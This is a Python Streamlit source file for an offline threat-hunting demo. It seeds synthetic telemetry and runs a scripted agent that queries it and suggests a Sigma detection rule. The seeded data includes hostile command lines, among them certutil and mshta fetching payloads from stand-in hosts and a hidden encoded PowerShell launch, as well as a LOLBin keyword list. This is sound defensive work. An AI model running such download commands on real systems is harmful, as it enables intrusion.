"""
HuntAgent – Offline Agentic Threat-Hunting Prototype
====================================================
Research / portfolio demo only. Uses synthetic telemetry.
No API keys, no cloud LLMs, fully offline.
"""

import streamlit as st
import duckdb
import pandas as pd
import numpy as np
from datetime import datetime, timedelta
import json
import re
from typing import Dict, List, Any, Optional, Tuple

# ---------------------------------------------------------------------------
# 1. Synthetic telemetry generation + DuckDB setup
# ---------------------------------------------------------------------------

@st.cache_resource
def init_db() -> duckdb.DuckDBPyConnection:
    con = duckdb.connect(database=":memory:")

    # ---- process_events ----
    hosts = ["ws-finance-01", "ws-hr-02", "srv-dc-01", "ws-dev-03", "srv-file-02"]
    users = ["alice.j", "bob.m", "svc_backup", "admin", "carol.k", "dave.p"]
    procs = [
        ("powershell.exe", "cmd.exe", "powershell -enc <base64>"),
        ("cmd.exe", "explorer.exe", "cmd /c whoami"),
        ("wmic.exe", "cmd.exe", "wmic process call create"),
        ("certutil.exe", "cmd.exe", "certutil -urlcache -split -f http://evil"),
        ("rundll32.exe", "explorer.exe", "rundll32 javascript:..."),
        ("mshta.exe", "explorer.exe", "mshta http://malicious"),
        ("svchost.exe", "services.exe", "C:\\Windows\\System32\\svchost.exe -k netsvcs"),
        ("chrome.exe", "explorer.exe", "chrome.exe --new-window"),
        ("outlook.exe", "explorer.exe", "outlook.exe"),
        ("python.exe", "cmd.exe", "python -c import socket..."),
    ]

    rows = []
    base = datetime(2026, 7, 28, 8, 0, 0)
    for i in range(400):
        h = np.random.choice(hosts)
        u = np.random.choice(users)
        p, parent, cmd = procs[np.random.randint(0, len(procs))]
        # inject a few living-off-the-land patterns
        if i % 47 == 0:
            p, parent, cmd = "powershell.exe", "cmd.exe", "powershell -NoP -W Hidden -Enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtAA=="
        if i % 61 == 0:
            p, parent, cmd = "certutil.exe", "cmd.exe", "certutil -urlcache -split -f http://10.0.0.99/payload.exe C:\\Users\\Public\\p.exe"
        ts = base + timedelta(minutes=np.random.randint(0, 60 * 24 * 2))
        rows.append((h, u, p, parent, cmd, ts))

    df_proc = pd.DataFrame(rows, columns=[
        "host", "user", "process_name", "parent_process", "command_line", "timestamp"
    ])
    con.execute("CREATE TABLE process_events AS SELECT * FROM df_proc")

    # ---- auth_events ----
    auth_rows = []
    for i in range(250):
        h = np.random.choice(hosts)
        u = np.random.choice(users)
        src = f"10.0.{np.random.randint(1, 5)}.{np.random.randint(10, 200)}"
        if i % 53 == 0:  # suspicious remote logon
            src = "185.220.101.45"
            u = "admin"
        result = np.random.choice(["success", "failure"], p=[0.85, 0.15])
        ts = base + timedelta(minutes=np.random.randint(0, 60 * 24 * 2))
        auth_rows.append((h, u, src, result, ts))
    df_auth = pd.DataFrame(auth_rows, columns=["host", "user", "source_ip", "result", "timestamp"])
    con.execute("CREATE TABLE auth_events AS SELECT * FROM df_auth")

    # ---- network_events ----
    net_rows = []
    for i in range(300):
        h = np.random.choice(hosts)
        dest = f"10.0.{np.random.randint(1, 5)}.{np.random.randint(10, 200)}"
        port = np.random.choice([80, 443, 445, 3389, 22, 53, 8080])
        bytes_sent = np.random.randint(100, 50000)
        if i % 41 == 0:  # beacon-like
            dest = "185.220.101.45"
            port = 443
            bytes_sent = np.random.randint(200, 800)
        ts = base + timedelta(minutes=np.random.randint(0, 60 * 24 * 2))
        net_rows.append((h, dest, port, bytes_sent, ts))
    df_net = pd.DataFrame(net_rows, columns=["host", "dest_ip", "dest_port", "bytes_sent", "timestamp"])
    con.execute("CREATE TABLE network_events AS SELECT * FROM df_net")

    # stored detection rules (manual promotion target)
    con.execute("""
        CREATE TABLE IF NOT EXISTS detection_rules (
            id INTEGER PRIMARY KEY,
            name VARCHAR,
            description VARCHAR,
            sigma_pseudo VARCHAR,
            promoted_at TIMESTAMP,
            hypothesis VARCHAR
        )
    """)
    return con


# ---------------------------------------------------------------------------
# 2. Tool functions (agent can call these)
# ---------------------------------------------------------------------------

def query_process_events(con: duckdb.DuckDBPyConnection, filters: Dict[str, Any]) -> pd.DataFrame:
    sql = "SELECT * FROM process_events WHERE 1=1"
    params = []
    if "host" in filters and filters["host"]:
        sql += " AND host = ?"
        params.append(filters["host"])
    if "process_name" in filters and filters["process_name"]:
        sql += " AND process_name ILIKE ?"
        params.append(f"%{filters['process_name']}%")
    if "command_line_contains" in filters and filters["command_line_contains"]:
        sql += " AND command_line ILIKE ?"
        params.append(f"%{filters['command_line_contains']}%")
    if "parent_process" in filters and filters["parent_process"]:
        sql += " AND parent_process ILIKE ?"
        params.append(f"%{filters['parent_process']}%")
    if "user" in filters and filters["user"]:
        sql += " AND user = ?"
        params.append(filters["user"])
    sql += " ORDER BY timestamp DESC LIMIT 50"
    return con.execute(sql, params).df()


def query_auth_events(con: duckdb.DuckDBPyConnection, filters: Dict[str, Any]) -> pd.DataFrame:
    sql = "SELECT * FROM auth_events WHERE 1=1"
    params = []
    if "host" in filters and filters["host"]:
        sql += " AND host = ?"
        params.append(filters["host"])
    if "user" in filters and filters["user"]:
        sql += " AND user = ?"
        params.append(filters["user"])
    if "source_ip" in filters and filters["source_ip"]:
        sql += " AND source_ip = ?"
        params.append(filters["source_ip"])
    if "result" in filters and filters["result"]:
        sql += " AND result = ?"
        params.append(filters["result"])
    sql += " ORDER BY timestamp DESC LIMIT 50"
    return con.execute(sql, params).df()


def query_network_events(con: duckdb.DuckDBPyConnection, filters: Dict[str, Any]) -> pd.DataFrame:
    sql = "SELECT * FROM network_events WHERE 1=1"
    params = []
    if "host" in filters and filters["host"]:
        sql += " AND host = ?"
        params.append(filters["host"])
    if "dest_ip" in filters and filters["dest_ip"]:
        sql += " AND dest_ip = ?"
        params.append(filters["dest_ip"])
    if "dest_port" in filters and filters["dest_port"]:
        sql += " AND dest_port = ?"
        params.append(int(filters["dest_port"]))
    sql += " ORDER BY timestamp DESC LIMIT 50"
    return con.execute(sql, params).df()


def get_host_summary(con: duckdb.DuckDBPyConnection, host: str) -> Dict[str, Any]:
    proc = con.execute(
        "SELECT process_name, COUNT(*) c FROM process_events WHERE host = ? GROUP BY 1 ORDER BY c DESC LIMIT 10",
        [host]
    ).df()
    auth = con.execute(
        "SELECT result, COUNT(*) c FROM auth_events WHERE host = ? GROUP BY 1",
        [host]
    ).df()
    net = con.execute(
        "SELECT dest_ip, COUNT(*) c FROM network_events WHERE host = ? GROUP BY 1 ORDER BY c DESC LIMIT 5",
        [host]
    ).df()
    return {
        "host": host,
        "top_processes": proc.to_dict(orient="records"),
        "auth_summary": auth.to_dict(orient="records"),
        "top_dest_ips": net.to_dict(orient="records"),
    }


# ---------------------------------------------------------------------------
# 3. Offline agent loop (simulates Gemini-style tool-use reasoning)
# ---------------------------------------------------------------------------

LOLBIN_KEYWORDS = {
    "powershell", "pwsh", "cmd", "wmic", "certutil", "rundll32", "mshta",
    "regsvr32", "cscript", "wscript", "bitsadmin", "living-off-the-land", "lolbin"
}

def agent_reason(hypothesis: str, step: int, previous_results: List[Dict]) -> Dict[str, Any]:
    """
    Deterministic ReAct-style decision maker.
    Returns: {"action": "call_tool"|"conclude", "tool": ..., "args": ..., "reasoning": ...}
    """
    hyp_lower = hypothesis.lower()

    # Step 0 – decide initial tool based on hypothesis keywords
    if step == 0:
        if any(k in hyp_lower for k in LOLBIN_KEYWORDS):
            return {
                "action": "call_tool",
                "tool": "query_process_events",
                "args": {"process_name": "powershell", "command_line_contains": "-enc"},
                "reasoning": "Hypothesis mentions living-off-the-land / PowerShell. Starting with process_events looking for encoded PowerShell."
            }
        if "auth" in hyp_lower or "login" in hyp_lower or "logon" in hyp_lower:
            return {
                "action": "call_tool",
                "tool": "query_auth_events",
                "args": {"result": "failure"},
                "reasoning": "Hypothesis related to authentication. Checking failed logons first."
            }
        if "network" in hyp_lower or "beacon" in hyp_lower or "c2" in hyp_lower:
            return {
                "action": "call_tool",
                "tool": "query_network_events",
                "args": {},
                "reasoning": "Hypothesis related to network activity. Pulling recent network events."
            }
        # default
        return {
            "action": "call_tool",
            "tool": "query_process_events",
            "args": {},
            "reasoning": "Generic hunt – starting with recent process events."
        }

    # Subsequent steps – refine based on previous findings
    last = previous_results[-1] if previous_results else {}
    last_tool = last.get("tool")
    last_df_summary = last.get("result_summary", "")

    if "powershell" in last_df_summary.lower() or "certutil" in last_df_summary.lower():
        # dig deeper into the host that showed the LOLBin
        host_match = re.search(r"host[s]?[:\s]+([a-z0-9\-]+)", last_df_summary, re.I)
        host = host_match.group(1) if host_match else "ws-finance-01"
        if step == 1:
            return {
                "action": "call_tool",
                "tool": "get_host_summary",
                "args": {"host": host},
                "reasoning": f"Suspicious LOLBin activity observed. Requesting full summary for host {host}."
            }
        if step == 2:
            return {
                "action": "call_tool",
                "tool": "query_network_events",
                "args": {"host": host},
                "reasoning": f"Checking network connections from {host} for possible C2."
            }
        if step == 3:
            return {
                "action": "call_tool",
                "tool": "query_auth_events",
                "args": {"host": host},
                "reasoning": f"Reviewing authentication events on {host} for lateral movement or privilege abuse."
            }

    if step >= 3 or (step >= 2 and "no obvious" in last_df_summary.lower()):
        return {
            "action": "conclude",
            "reasoning": "Sufficient evidence collected across process, network and auth telemetry. Preparing final hunt report."
        }

    # fallback refine
    return {
        "action": "call_tool",
        "tool": "query_process_events",
        "args": {"process_name": "cmd"},
        "reasoning": "Broadening search to cmd.exe parent processes."
    }


def run_agent(con: duckdb.DuckDBPyConnection, hypothesis: str, max_steps: int = 5) -> Tuple[List[Dict], Dict]:
    """
    Main agent loop. Returns (trace, final_report)
    """
    trace = []
    previous_results = []

    for step in range(max_steps):
        decision = agent_reason(hypothesis, step, previous_results)

        entry = {
            "step": step + 1,
            "reasoning": decision["reasoning"],
            "action": decision["action"],
            "tool": decision.get("tool"),
            "args": decision.get("args"),
            "result_summary": None,
            "raw_rows": 0,
        }

        if decision["action"] == "conclude":
            trace.append(entry)
            break

        # Execute the chosen tool
        tool = decision["tool"]
        args = decision.get("args") or {}

        try:
            if tool == "query_process_events":
                df = query_process_events(con, args)
                summary = f"Returned {len(df)} process events. "
                if not df.empty:
                    summary += f"Top processes: {df['process_name'].value_counts().head(3).to_dict()}. "
                    summary += f"Hosts: {df['host'].unique()[:3].tolist()}. "
                    if df["command_line"].str.contains("-enc|urlcache|javascript", case=False, na=False).any():
                        summary += "⚠️ Suspicious encoded / download command lines present."
                else:
                    summary += "No matching rows."
            elif tool == "query_auth_events":
                df = query_auth_events(con, args)
                summary = f"Returned {len(df)} auth events. "
                if not df.empty:
                    summary += f"Results: {df['result'].value_counts().to_dict()}. "
                    summary += f"Source IPs: {df['source_ip'].unique()[:4].tolist()}."
            elif tool == "query_network_events":
                df = query_network_events(con, args)
                summary = f"Returned {len(df)} network events. "
                if not df.empty:
                    summary += f"Top dest IPs: {df['dest_ip'].value_counts().head(3).to_dict()}."
            elif tool == "get_host_summary":
                host = args.get("host", "")
                summary_dict = get_host_summary(con, host)
                summary = json.dumps(summary_dict, default=str)[:400]
                df = pd.DataFrame()  # placeholder
            else:
                summary = "Unknown tool"
                df = pd.DataFrame()

            entry["result_summary"] = summary
            entry["raw_rows"] = len(df) if isinstance(df, pd.DataFrame) else 0
            previous_results.append({"tool": tool, "result_summary": summary})

        except Exception as e:
            entry["result_summary"] = f"Tool error: {str(e)}"
            previous_results.append({"tool": tool, "result_summary": entry["result_summary"]})

        trace.append(entry)

    # Build final report
    findings = []
    fp_likelihood = "Medium – synthetic data contains deliberate LOLBin & external-IP patterns for demo purposes."
    sigma = None
    pattern_found = False

    for t in trace:
        if t.get("result_summary") and "Suspicious" in str(t["result_summary"]):
            findings.append(t["result_summary"])
            pattern_found = True
        if t.get("result_summary") and ("185.220" in str(t["result_summary"]) or "certutil" in str(t["result_summary"]).lower()):
            pattern_found = True
            findings.append(t["result_summary"])

    if pattern_found:
        sigma = """title: Suspicious LOLBin Encoded PowerShell or Certutil Download
status: experimental
description: Detects PowerShell with -Enc or certutil urlcache download patterns often used in living-off-the-land attacks.
logsource:
  category: process_creation
  product: windows
detection:
  selection_ps:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: '-enc'
  selection_cert:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - '-f'
  condition: selection_ps or selection_cert
falsepositives:
  - Legitimate admin scripts (review context)
level: high"""
        fp_likelihood = "Low-Medium – the observed command-line patterns are highly specific; still validate against known admin activity."

    if not findings:
        findings = ["No high-confidence malicious patterns matched the hypothesis in the current synthetic dataset window."]
        fp_likelihood = "N/A – no strong pattern surfaced."

    report = {
        "hypothesis": hypothesis,
        "key_findings": findings,
        "false_positive_likelihood": fp_likelihood,
        "suggested_detection_rule": sigma,
        "steps_taken": len(trace),
    }
    return trace, report


# ---------------------------------------------------------------------------
# 4. Streamlit UI
# ---------------------------------------------------------------------------

st.set_page_config(page_title="HuntAgent", page_icon="🕵️", layout="wide")
st.title("🕵️ HuntAgent – Offline Agentic Threat-Hunting Prototype")
st.caption("Synthetic telemetry · DuckDB · ReAct-style agent loop · Zero API keys")

con = init_db()

# Sidebar info
with st.sidebar:
    st.header("About")
    st.markdown("""
**HuntAgent** is a research / portfolio prototype.

- Generates realistic synthetic process, auth & network telemetry
- Agent decides which tool to call, evaluates results, iterates
- Produces a structured hunt report + optional Sigma-style rule
- Analyst must **manually promote** any suggested rule

**Not connected to any live production systems.**
    """)
    st.markdown("---")
    st.markdown("**Example hypotheses**")
    examples = [
        "look for potential living-off-the-land binary abuse",
        "investigate possible encoded PowerShell execution",
        "check for suspicious external authentication",
        "hunt for network beacons to unusual destinations",
    ]
    for ex in examples:
        if st.button(ex, key=ex):
            st.session_state["hypothesis"] = ex

# Main input
hypothesis = st.text_area(
    "Hunting hypothesis",
    value=st.session_state.get("hypothesis", "look for potential living-off-the-land binary abuse"),
    height=80,
)

col1, col2 = st.columns([1, 4])
with col1:
    max_steps = st.number_input("Max agent steps", 1, 8, 5)
with col2:
    run_btn = st.button("▶ Start Hunt", type="primary", use_container_width=True)

if "trace" not in st.session_state:
    st.session_state.trace = []
    st.session_state.report = None

if run_btn and hypothesis.strip():
    with st.spinner("Agent investigating…"):
        trace, report = run_agent(con, hypothesis.strip(), max_steps=max_steps)
        st.session_state.trace = trace
        st.session_state.report = report

# Live trace view
st.subheader("Agent Investigation Trace")
if st.session_state.trace:
    for entry in st.session_state.trace:
        with st.expander(f"Step {entry['step']} – {entry['action'].upper()}" + (f" · {entry['tool']}" if entry.get('tool') else ""), expanded=True):
            st.markdown(f"**Reasoning:** {entry['reasoning']}")
            if entry.get("tool"):
                st.code(f"Tool: {entry['tool']}\nArgs: {json.dumps(entry.get('args') or {}, indent=2)}", language="json")
            if entry.get("result_summary"):
                st.info(entry["result_summary"])
else:
    st.info("Enter a hypothesis and click **Start Hunt** to begin.")

# Final report
st.subheader("Hunt Report")
if st.session_state.report:
    r = st.session_state.report
    st.markdown(f"**Hypothesis:** {r['hypothesis']}")
    st.markdown(f"**Steps taken:** {r['steps_taken']}")
    st.markdown("**Key findings:**")
    for f in r["key_findings"]:
        st.markdown(f"- {f}")
    st.markdown(f"**False-positive likelihood:** {r['false_positive_likelihood']}")

    if r["suggested_detection_rule"]:
        st.markdown("**Suggested detection rule (pseudo-Sigma):**")
        st.code(r["suggested_detection_rule"], language="yaml")

        if st.button("✅ Promote rule to stored rules table (manual approval)"):
            # insert into detection_rules
            next_id = con.execute("SELECT COALESCE(MAX(id),0)+1 FROM detection_rules").fetchone()[0]
            con.execute(
                """
                INSERT INTO detection_rules (id, name, description, sigma_pseudo, promoted_at, hypothesis)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                [
                    next_id,
                    "LOLBin Encoded PowerShell / Certutil",
                    "Promoted from HuntAgent investigation",
                    r["suggested_detection_rule"],
                    datetime.utcnow(),
                    r["hypothesis"],
                ],
            )
            st.success(f"Rule promoted (id={next_id}). Analyst approval recorded.")
            st.balloons()
    else:
        st.warning("No high-confidence rule suggested for this hunt.")

# Show currently stored rules
with st.expander("Stored detection rules (promoted)"):
    rules_df = con.execute("SELECT * FROM detection_rules ORDER BY promoted_at DESC").df()
    if rules_df.empty:
        st.write("No rules promoted yet.")
    else:
        st.dataframe(rules_df, use_container_width=True)